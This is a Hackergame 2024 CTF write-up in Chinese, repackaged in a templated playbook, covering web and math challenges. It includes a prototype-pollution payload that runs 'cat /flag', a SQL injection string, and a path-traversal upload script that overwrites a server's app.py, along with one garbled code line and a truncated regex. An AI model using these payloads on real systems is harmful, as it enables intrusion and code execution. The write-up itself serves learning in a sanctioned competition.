# Frank's Hackergame 2024 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-26AF18038F26AE82`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/Frank/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Frank/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

直接等不及了，马上启动！，发现链接跳转到?pass=false，于是改成true，就出flag了 <REDACTED_FLAG>

## Concept

直接等不及了，马上启动！，发现链接跳转到?pass=false，于是改成true，就出flag了 <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Frank's Hackergame 2024 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 比大小王
- Node.js is Web Scale
- PaoluGPT
- 强大的正则表达式

## Tools

netcat, python, pwntools, file

## Phases

### analysis: 比大小王

鉴定为最热最新时尚潮流，之前 ZJUCTF 才做过这样的题，真是刺激又好玩啊（！ 打开 Console，看了眼 script 的内容，发现是通过一个 submit 的函数调用提交答案的，那我手动提交不就好了，直接在 Console 里写代码 然后会提示时空穿越，猜测服务器也有一个计时器，那就等个几秒快结束提交就好了 <REDACTED_FLAG>

```javascript
for (var i in state.values) {
    if (state.values[i][0]state.values[i][1]) state.inputs.push('>')
}
inputs = state.inputs
submit(inputs)
```

### analysis: Node.js is Web Scale

查看源代码，可以看到这一段处理输入的 keys 是直接 split 的，那就可以嵌套键了，上原型链污染，设置 key 为 proto.injection，value 为 cat /flag，再访问 /execute?cmd=injection 就可以拿到 flag 了 <REDACTED_FLAG>

```javascript
// POST /set - Set a key-value pair in the store
app.post("/set", (req, res) => {
  const { key, value } = req.body;

  const keys = key.split(".");
  let current = store;

  for (let i = 0; i < keys.length - 1; i++) {
    const key = keys[i];
    if (!current[key]) {
      current[key] = {};
    }
    current = current[key];
  }

  // Set the value at the last key
  current[keys[keys.length - 1]] = value;

  res.json({ message: "OK" });
});
```

### analysis: PaoluGPT

第一问从词条里找 flag，就写了个爬虫速速结束，没什么好说的，藏在 6f85a472-7011-4285-a482-a365e44b5ed5 里 第二问看源文件的 SQL 语句 诶，怎么有个 show = true，那必定藏在 show = false 了，SQL 注入启动，访问 /view?conversation_id=' or shown = false --' 拉到底部就是第二个 flag <REDACTED_FLAG> <REDACTED_FLAG>

```python
@app.route("/list")
def list():
    results = execute_query("select id, title from messages where shown = true", fetch_all=True)
    messages = [Message(m[0], m[1], None) for m in results]
    return render_template("list.html", messages=messages)
```

### analysis: 强大的正则表达式

第一问想到判定 16 能否被整除看尾数是不是 16 的倍数，枚举一下尾数就好了 第二问去 Google 了相关内容，找到一篇 Stack Overflow，里面介绍了 DFA 的有关内容，但我没学过加上时间紧张，直接找了轮子生成了，轮子大法好（！ 顺便提醒一下，不要粘到浏览器 xterm 里，应该是单行过长被截了（？），会过不掉，要在本地开 nc 连接 <REDACTED_FLAG> <REDACTED_FLAG>

**Expected:** (0|1|2|3|4|5|6|7|8|9)*(0000|0016|0032|0048|0064|0080|0096|0112|0128|0144|0160|0176|0192|0208|0224|0240|0256|0272|0288|0304|0320|0336|0352|0368|0384|0400|0416|0432|0448|0464|0480|0496|0512|0528|0544|0560|0576|0592|0608|0624|0640|0656|0672|0688|0704|0720|0736|0752|0768|0784|0800|0816|0832|0848|0864|0880|0896|0912|0928|0944|0960|0976|0992|1008|1024|1040|1056|1072|1088|1104|1120|1136|1152|1168|1184|1200|1216|1232|1248|1264|1280|1296|1312|1328|1344|1360|1376|1392|1408|1424|1440|1456|1472|1488|1504|1520|1536|1552|1568|1584|1600|1616|1632|1648|1664|1680|1696|1712|1728|1744|1760|1776|1792|1808|1824|1840|1856|1872|1888|1904|1920|1936|1952|1968|1984|2000|2016|2032|2048|2064|2080|2096|2112|2128|2144|2160|2176|2192|2208|2224|2240|2256|2272|2288|2304|2320|2336|2352|2368|2384|2400|2416|2432|2448|2464|2480|2496|2512|2528|2544|2560|2576|2592|2608|2624|2640|2656|2672|2688|2704|2720|2736|2752|2768|2784|2800|2816|2832|2848|2864|2880|2896|2912|2928|2944|2960|2976|2992|3008|3024|3040|3056|3072|3088|3104|31
...
(0|1101|111(011)*0101|(1000|111(011)*(1|00)00)(10|01(011)*(1|00)00)*(001|01(011)*0101)|(1001|111(011)*(1|00)01|(1000|111(011)*(1|00)00)(10|01(011)*(1|00)00)*(11|01(011)*(1|00)01))11|(1010|111(011

### analysis: 优雅的不等式

思路来源于如何优雅地证明 $\pi$ 的立方大于 31，大佬讲了注意力的来源（* $$ \<REDACTED_FLAG> 2 m \equiv n \bmod 4 \Rightarrow \int_0^1 \<REDACTED_FLAG>{1+x^2} d x=z-\pi \\ (m, n)=(3,2),(5,2),(4 k, 4 k) \cdots \<REDACTED_FLAG> $$ 一开始试的 $m=5$ 和 $n=2$，然后可以通过 Easy，Hard 精度不够 于是开了 Mathematica 帮我算了算 然后丢给 Sympy 就好了（不给 Sympy 上压力 ATTENTION is all you need! <REDACTED_FLAG> <REDACTED_FLAG>

```python
import numpy as np
import sympy
import pwn
import time

r=pwn.remote('{target_ip}', 14514)
time.sleep(2)
print(r.recv())
r.sendline(token)
time.sleep(2)
x,a = sympy.symbols('x,a')
eq = (-19812862426748847450700524950934251480543711738389516063357602688377780058039093204490404251005561 - 1286403201230523828226905/(-1 + a))/6306629984033528273161447763685161613920002253047080803323924073224122703966811721717856075776000

for i in range(40):
    data = str(r.recv(),encoding='UTF-8')
    print(data)
    index1 = data.find('=')
    index2 = data.find('Enter')
    x,a = sympy.symbols('x,a')
    frac = sympy.sympify(data[index1+1:index2-1])
    aans = sympy.solve(eq+frac, a)
    ans = sympy.simplify(x**96*(1 - x)**96*(1 + aans[0]*x**2)/(1 + x**2)/70368744177664/(1 - aans[0]))
    print('-----------    %d    -----------' % (i+1))
    print(ans)
    r.sendline(str(ans).encode('UTF-8'))
    if i == 39:
        r.interactive()
    time.sleep(1)
```

### analysis: 关灯

到底是谁在关第四盏灯啊？ 经典的 Lights Out 问题，但拓展到了三维，照葫芦画瓢解线性方程组就可以了 由于是布尔方程组，不知道 GF(2) 的我，找不到轮子，就手写高斯消元了 当然，直接开了 $n^6$ 的数组必然是会爆内存的，可以稀疏矩阵优化一下，不过应对前 3 问够了，第 4 问算法优化也不太会（可怜一下大一上还没上线代的孩子* <REDACTED_FLAG> <REDACTED_FLAG> <REDACTED_FLAG>

```python
from numba import njit
import numpy as np

@njit
def gaussin(X, n):
    for k in range(0, n):
        i = k
        while i<n and X[i,k]==0:
            i+=1
        if i==n:
            continue
        if i!=k:
            tmp = X[i, :].copy()
            X[i, :] = X[k, :]
            X[k, :] = tmp
        for i in range(n):
            if k!=i and X[i][k]:
                X[i][k:] = X[k][k:]^X[i][k:]
    return(X[:,n])

@njit
def initial(n):
    A = np.zeros((n**3, n**3), dtype=np.uint)
    for x in range(n):
        for y in range(n):
            for z in range(n):
                i = x * n**2 + y * n + z
                A[i, i] = 1
                neighbors = [
                    (x + 1, y, z), (x - 1, y, z),
                    (x, y + 1, z), (x, y - 1, z),
                    (x, y, z + 1), (x, y, z - 1)
                ]
                for nx, ny, nz in neighbors:
                    if 0 <= nx < n and 0 <= ny < n and 0 <= nz < n:
                        j = nx * n**2 + ny * n + nz
                        A[j, i] = 1
    return A

initial(1)
gaussin(np.array([[1,1]]),1)

init_st = input()

n = int(np.cbrt(len(init_st)))
A = initial(n)
B = np.transpose(np.array([[int(char) for char in init_st]],dtype=np.uint))

C = np.hstack((A, B))
ans = gaussin(C,n**3)
print(''.join(map(str,ans)))
```

### analysis: 禁止内卷

不看题的孩子早遭罪，看到可以计算平方差，用平方差公式就试两次就能出真实值了，但是，欸： sanitize 这种事不要啊啊啊啊！然后思路转回到 flask 上，没用过 flask，看了几篇文章试图获得 debug console 无果，然后注意到路径没过滤，就尝试上传文件覆盖掉这个 app.py 就可以了 用了 httpx 篡改请求，发送覆盖就可以直接出 flag 了 <REDACTED_FLAG>

```python
def get_answer():
    # scoring with answer
    # I could change answers anytime so let's just load it every time
    with open("answers.json") as f:
        answers = json.load(f)
        # sanitize answer
        for idx, i in enumerate(answers):
            if i < 0:
                answers[idx] = 0
    return answers
```

### analysis: 禁止内卷 (command 2)

不看题的孩子早遭罪，看到可以计算平方差，用平方差公式就试两次就能出真实值了，但是，欸： sanitize 这种事不要啊啊啊啊！然后思路转回到 flask 上，没用过 flask，看了几篇文章试图获得 debug console 无果，然后注意到路径没过滤，就尝试上传文件覆盖掉这个 app.py 就可以了 用了 httpx 篡改请求，发送覆盖就可以直接出 flag 了 <REDACTED_FLAG>

```python
import httpx

files = {'file': ('../web/app.py',open('app.py','rb'))}
r = httpx.post('/submit',files=files,follow_redirects=True)
print(r.text)
```

### analysis: 零知识数独

第一问纯做数独，随便找个 sudoku solver 就可以解决（能不动脑子的才不会翻网页源代码呢（哼 第二问算是一个对零知识的 intro，看一下 snarkjs 的文档学一下就行（不知道我用 circom 编译后为什么会报错，可以直接用下面这条指令 input.json 的格式观察一下 sudoku.circom 就可以得到 （第三问找漏洞失败了 <REDACTED_FLAG> <REDACTED_FLAG>

```bash
snarkjs g16f input.json sudoku.wasm sudoku.zkey proof.json public.json
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/Frank/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/Frank/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
